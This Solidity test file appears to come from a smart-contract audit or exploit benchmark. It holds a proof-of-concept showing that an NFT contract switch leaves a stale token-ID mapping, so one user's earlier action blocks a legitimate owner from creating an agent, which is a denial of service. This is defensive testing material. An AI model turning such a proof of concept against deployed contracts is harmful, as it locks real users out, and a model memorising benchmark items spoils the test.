// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L11_r4 is ExhibitHarness {
    MockERC721 internal oldNFT;
    MockERC721 internal newNFT;

    address internal constant ALICE = address(0xA11CE1);
    address internal constant BOB = address(0xB0B);
    address internal constant CAROL = address(0xCA201);

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";

    function _setup() private {
        oldNFT = new MockERC721();
        newNFT = new MockERC721();

        // ALICE owns tokenId 4 on the OLD contract (she will mark it Pickup)
        oldNFT.mint(ALICE, 4);
        // CAROL owns tokenId 5 on the OLD contract (legitimate before-probe user)
        oldNFT.mint(CAROL, 5);
        // BOB owns tokenId 4 on the NEW contract (legitimate after-probe user)
        newNFT.mint(BOB, 4);

        blueprint.setNFTContractAddress(address(oldNFT));
        blueprint.addWhitelistAddress(CAROL);
    }

    function _beforeProbe() private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            bytes32(uint256(1)),
            PROPOSAL,
            address(0),
            SERVER,
            uint256(5)
        );

        vm.startPrank(CAROL);
        bool ok = _probe("createAgentWithWhitelistUsers", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function _attack() private {
        _attacker(ALICE);

        // ALICE marks tokenId 4 as Pickup on the OLD contract
        vm.startPrank(ALICE);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), PROPOSAL, address(0), SERVER, 4);
        vm.stopPrank();

        // Owner switches the NFT contract and whitelists BOB
        blueprint.setNFTContractAddress(address(newNFT));
        blueprint.addWhitelistAddress(BOB);
    }

    function _afterProbe() private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            bytes32(uint256(3)),
            PROPOSAL,
            address(0),
            SERVER,
            uint256(4)
        );

        vm.startPrank(BOB);
        bool ok = _probe("createAgentWithWhitelistUsers", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);

        _setup();

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "before probe should succeed");

        _attack();

        bool okAfter = _afterProbe();
        assertFalse(okAfter, "expected DoS: stale nftTokenIdMap blocks Bob");
    }
}

